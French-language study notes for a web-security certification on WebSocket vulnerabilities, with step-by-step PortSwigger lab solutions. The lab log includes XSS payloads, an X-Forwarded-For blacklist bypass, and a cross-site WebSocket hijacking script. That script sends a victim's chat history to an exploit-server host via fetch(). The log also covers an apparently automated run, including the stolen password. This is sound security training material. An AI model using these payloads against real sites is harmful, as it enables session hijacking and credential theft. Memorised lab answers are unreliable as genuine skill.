---
tags: [bscp, client-side, websockets]
niveau: practitioner
statut: à faire
---
# WebSocket vulnerabilities

## En bref
- Les WebSockets sont très utilisés dans les applications web modernes. Ils établissent via HTTP et permettent des connexions de longue durée avec une communication asynchrone dans les deux sens.
- Usages: exécuter des actions utilisateurs, transmettre des informations sensibles.
- Presque toutes les failles web possible avec HTTP classiques peuvent aussi apparaître dans les communications WebSocket.
![](WebSockets.png)

## Types et variantes
### Vulnérabilités liées au WebSocket
- Toute faille web peut apparaitre via du WebSockets:
	- Les entrées utilisateur envoyées au serveur peuvent être traitées de façon non sécurisée comme la SQLi, XXE, ...
	- Certaines failles (blind) via WebSocket ne se détectent pas qu'avec des techniques (OAST).
	- Si des données contrôlées par l'attaquant sont relayées à d'autres utilisateurs via WebSocket, cela peut mener à des XSS ou à d'autres failles côté client.
### Exploiter en altérant les messages
- La plupart des failles liées aux entrées se repèrent et s'exploitent en modifiant le contenu des messages WebSocket.
	- Exemple: un chat envoie les messages via WebSocket:
```json
{"message":"Bonjour Carlos"}
```
- Le serveur relaie le contenu à l'autre utilisateur, qui l'affiche ainsi :
```html
<td>Bonjour Carlos</td>
```
- Sans autre traitement des entrées ni protection, l'attaquant obtient un XSS (PoC) avec ce message :
```json
{"message":"<img src=1 onerror='alert(1)'>"}
```
### Exploiter en altérant le handshake
Certaines failles WebSocket ne se détectent pas et ne s'exploite qu'en manipulant le handshake. Elles proviennent souvent de défauts de conceptions:
- Confiance mal placée dans les en-têtes HTTP pour des décisions pour des décisions de sécurité, comme `X-Forwarded-For`.
- Faille dans la gestion de session: le contexte de session de messages WebSocket est généralement celui du message de handshake.
- Surface d'attaque introduite par les en-têtes HTTP personnalisés de l'application.

Si le handshake est vulnérable au CSRF, la page de l'attaquant ouvre une WebSocket cross-site vers le site vulnérable. La suite dépend entièrement de la logique de l'application et de son usage des WebSockets. L'attaquant peut :
- envoyer des messages WebSocket pour effectuer des actions non autorisées au nom de la victime ;
- envoyer des messages WebSocket pour récupérer des données sensibles ;
- parfois, simplement attendre les messages entrants qui contiennent des données sensibles.
### Cross-site WebSocket hijacking (CSWSH)
- **Principe**: l'attaquant établie une connexion WebSocket cross-site depuis un site qu'il contrôle. C'est une faille CSRF sur le handshake WebSocket.
- **Impact**: actions privilégiées au nom de la victime, ou capture de données sensible auxquelles il a accès.
- **Condition**: la requête de handshake repose uniquement sur des cookies HTTP pour la session, sans jeton CSRF ni autre valeur imprévisible.
- **Attaque**: l'attaquant héberge une page malveillante sur son domaine, ouvre une connexion WebSocket cross-site vers l'application vulnérable. L'application traite alors la connexion dans le contexte de session de la victime.
- **Conséquence**: la page de l'attaquant peut envoyer des messages arbitraires au serveur et ainsi lire les messages renvoyés.
- **Différence avec la CSRF**: l'intéraction est bidirectionnelle. L'attaquant envoie et lit, il ne se contente pas de déclencher une action à l'aveugle.

## Comment détecter
- Détecter une faille WebSocket revient à manipuler les WebSockets d'une façon que l'application n'attends pas avec BurpSuite.
- Burp permet de :
	- Intercepter et modifier les messages WebSocket.
	- Rejouer et générer de nouveaux messages WebSockets
	- Manipuler les connexions WebSockets.
### Détecter un CSWSH
- Le CSWSH état un CSRF sur le handshake, la première étape est d'examiner les handshakes WebSockets de l'application et de vérifier s'ils sont protégés contre le CSRF.
- Chercher un message de handshake qui repose uniquement sur des cookies HTTP pour la session et ne contient aucun jeton ni autre valeur imprévisible dans ses paramètres.
- Ce handshake est vulnérable au CSRF: le jeton de session ne passe que par un cookie.
```http
GET /chat HTTP/1.1
Host: normal-website.com
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=KOsEJNuflw4Rd9BDNrVmvwBF9rEijeE2
Upgrade: websocket
```
- `Sec-WebSocket-Key` contient une valeur aléatoire qui évite les erreurs de proxys avec cache. Il ne sert ni à l'authentification ni à la gestion de session, donc ne compte pas comme protection CSRF.
### Intercepter et modifier avec Burp Proxy
1. Ouvrir le navigateur Burp.
2. Utiliser la fonctionnalité de l'application qui passe par WebSocket. Vérifier qu'elle l'utilise bien : des entrées apparaissent dans l'onglet WebSockets history de Burp Proxy.
3. Dans Proxy/Intercept, activer l'interception
4. Chaque message WebSocket (client vers serveur ou serveur vers client) s'affiche dans intercept: on peut le lire ou le modifier.
### Manipuler la connexion (handshake)
- Il faut parfois manipuler le handshake qui établit la connexion WebSocket dans trois cas:
	- élargir la surface d'attaque.
	- Une attaque casse la connexion et il faut en rouvrir une.
	- Les tokens ou autre données de la requête de la handshake initiale sont périmés et doivent être mis à jour.
- Pour cela dans Burpsuite:
	- Envoyer un message WebSocket au Repeater.
	- Cliquer sur l'icône en forme de crayon à coté de l'URL de la WebSocket. L'assistant permet de se connecter à une WebSocket déjà connecté, de cloner une connexion, ou de se reconnecter.
	- Pour un clone ou une reconnexion, l'assistant affiche tous les détails de la requête de handshake: les modifier avant l'envoi.
	- Clic sur Connect: Burp tente le handshake configuré et affiche le résultat. Si la nouvelle connexion est établie, on peut s'en servir pour envoyer des nouveaux messages dans Repeater.
#### Impact
- **Actions non autorisées au nom de la victime.** Comme en CSRF classique, l'attaquant envoie des messages arbitraires au serveur. Si l'application s'appuie sur des messages WebSocket émis par le client pour des actions sensibles, il génère ces messages depuis un autre domaine et déclenche ces actions.
- **Récupération de données sensibles.** Grâce à l'interaction bidirectionnelle, il peut intercepter les messages émis par le serveur et capturer les données de la victime.

## Comment exploiter (principe)
- 

## Pièges et points d'attention BSCP
- 

## Prévention
- 

## Labs PortSwigger
- [ ] Apprentice
- [ ] Practitioner
- [ ] Expert

## Journal des labs
### Lab: Manipulating WebSocket messages to exploit vulnerabilities
This online shop has a live chat feature implemented using WebSockets.
Chat messages that you submit are viewed by a support agent in real time.
To solve the lab, use a WebSocket message to trigger an `alert()` popup in the support agent's browser.
#### Solution
1. Click "Live chat" and send a chat message.
2. In Burp Proxy, go to the WebSockets history tab, and observe that the chat message has been sent via a WebSocket message.
3. Using the browser, send a new message containing a `<` character.
4. In Burp Proxy, find the corresponding WebSocket message and observe that the `<` has been HTML-encoded by the client before sending.
5. Ensure that Burp Proxy is configured to intercept WebSocket messages, then send another chat message.
6. Edit the intercepted message to contain the following payload:
    `<img src=1 onerror='alert(1)'>`
7. Observe that an alert is triggered in the browser. This will also happen in the support agent's browser
### Lab: Manipulating the WebSocket handshake to exploit vulnerabilities
This online shop has a live chat feature implemented using WebSockets.
It has an aggressive but flawed XSS filter.
To solve the lab, use a WebSocket message to trigger an `alert()` popup in the support agent's browser.
#### Solution
1. Dans Burp browser, visiter /chat. Une erreur 401 "This address is blacklisted" s'affiche. C'est normal, c'est le point à bypass.
2. Dans Proxy > HTTP history, trouver la requête GET /chat qui a renvoyé 401. Clic droit → Send to Repeater.
3. Dans Repeater, ajouter la ligne d'en-tête :
X-Forwarded-For: 1.1.1.1
   Envoyer. Tu obtiens 200 avec le HTML du chat et le formulaire qui pointe vers wss://<lab>/chat.
4. Toujours dans la requête du Repeater (celle avec X-Forwarded-For: 1.1.1.1), clic droit → Send to Repeater as WebSocket (ou "Upgrade to WebSocket" selon la version de Burp).
5. Dans le nouvel onglet WebSocket, le handshake porte déjà X-Forwarded-For: 1.1.1.1. Cliquer Connect. Le serveur répond 101 Switching Protocols.
6. Dans la zone Message du Repeater WS, envoyer :
```html
<img src=1 onerror='alert(1)'>
```
1. Le lab bascule en Solved dès que le bot support agent lit le transcript.

### Lab: Cross-site WebSocket hijacking

This online shop has a live chat feature implemented using WebSockets.
To solve the lab, use the exploit server to host an HTML/JavaScript payload that uses a cross-site WebSocket hijacking attack to exfiltrate the victim's chat history, then use this gain access to their account.
**Solution**
 Reconnaissance du handshake
1. Dans Burp browser, ouvrir le lab et cliquer "Live chat". Envoyer un message bidon.
2. Dans Proxy > WebSockets history, repérer la connexion `wss://<LAB-ID>.web-security-academy.net/chat`.
3. Dans Proxy > HTTP history, retrouver la requête `GET /chat` qui porte le handshake (réponse `101 Switching Protocols`). Vérifier qu'elle contient uniquement `Cookie: session=...` comme marqueur d'identité : pas de jeton CSRF, pas de header personnalisé, pas de valeur imprévisible dans la query. C'est la condition d'exploitation du CSWSH.
4. Observer dans WebSockets history le trafic qui suit l'ouverture. Dès que la connexion s'établit, le client envoie `READY` et le serveur renvoie en rafale les anciens messages du transcript. C'est ce rejeu qu'on va voler.
**Payload sur l'exploit server**
5. Aller sur l'exploit server et coller dans Body :
```html
<script>
    var ws = new WebSocket('wss://<LAB-ID>.web-security-academy.net/chat');
    ws.onopen = function() {
        ws.send("READY");
    };
    ws.onmessage = function(event) {
        fetch('https://<EXPLOIT-SERVER-ID>.exploit-server.net/log?msg=' + encodeURIComponent(event.data));
    };
</script>
```
6. Remplacer `<LAB-ID>` par l'host du lab et `<EXPLOIT-SERVER-ID>` par celui de l'exploit server. Store.
7. Cliquer View exploit depuis ton propre navigateur pour valider que la WS s'ouvre et que `fetch` ne plante pas. Tu n'as pas la session de carlos, donc le transcript renvoyé sera vide, c'est normal.
**Livraison et récupération**
8. Cliquer Deliver exploit to victim. La victime (bot authentifié) charge la page, son navigateur ouvre la WS vers `/chat` et le cookie `session=` part avec le handshake cross-site : c'est tout le mécanisme du CSWSH. Le serveur rejoue tout le transcript, chaque message est pushé vers `/log` de l'exploit server.
9. Ouvrir Access log de l'exploit server. Chercher les lignes `GET /log?msg=...`. Décoder l'URL-encode (dans Burp : Decoder, ou clic droit > Convert selection > URL > URL-decode).
10. Dans le transcript décodé, un message contient les identifiants de carlos (le bot support fait rappeler à l'utilisateur son nom d'utilisateur et son mot de passe au début du chat, c'est la mécanique du lab).
11. Aller sur `/login`, s'authentifier avec `carlos` + le mot de passe trouvé. Le lab passe en Solved.
**Run réel (automatisé via MCP Burp, 2026-12-07)**
- Lab host : `0a1a003603a170f9808e035a00f10096.web-security-academy.net`
- Exploit server : `exploit-0a5f005a036370e48007026501060099.exploit-server.net`
- Chemin stocké : `/exploit`, exfil vers `/exfil?msg=...` sur le même host.
- POST d'enregistrement : `urlIsHttps=on&responseFile=%2Fexploit&responseHead=HTTP%2F1.1+200+OK%0A...&responseBody=<payload+URL-encoded>&formAction=STORE` puis même payload avec `formAction=DELIVER_TO_VICTIM`.
- Délai bot observé : ~2 min entre `DELIVER_TO_VICTIM` et l'arrivée des GET `/exfil?msg=...` (IP interne `10.0.3.112`).
- Transcript exfiltré, ligne clé :
```
{"user":"Hal Pline","content":"No problem carlos, it&apos;s ya83cgmzv88q5c2y1fvl"}
```
- Login `POST /login` avec `username=carlos&password=ya83cgmzv88q5c2y1fvl&csrf=<token>` → 302 vers `/my-account?id=carlos`, bannière passe à `is-solved`.
**Gotchas vus sur ce run**
- Le bot ne vient pas immédiatement après le POST `DELIVER_TO_VICTIM`. Prévoir une attente d'au moins 60-120s avant de râler sur l'access log. Si tu spam DELIVER en moins de 10s, la file de delivery peut se collapse.
- Le bot exécute bien `fetch()` même vers un chemin inexistant (404) : seul le fait que la requête soit loggée compte pour l'exfil. Pas besoin d'un endpoint réel.
- Si l'exploit server renvoyait HTTP au lieu d'HTTPS (checkbox `urlIsHttps` décochée), le `fetch()` planterait en mixed content depuis la page servie par un domaine HTTPS. Garder HTTPS partout.
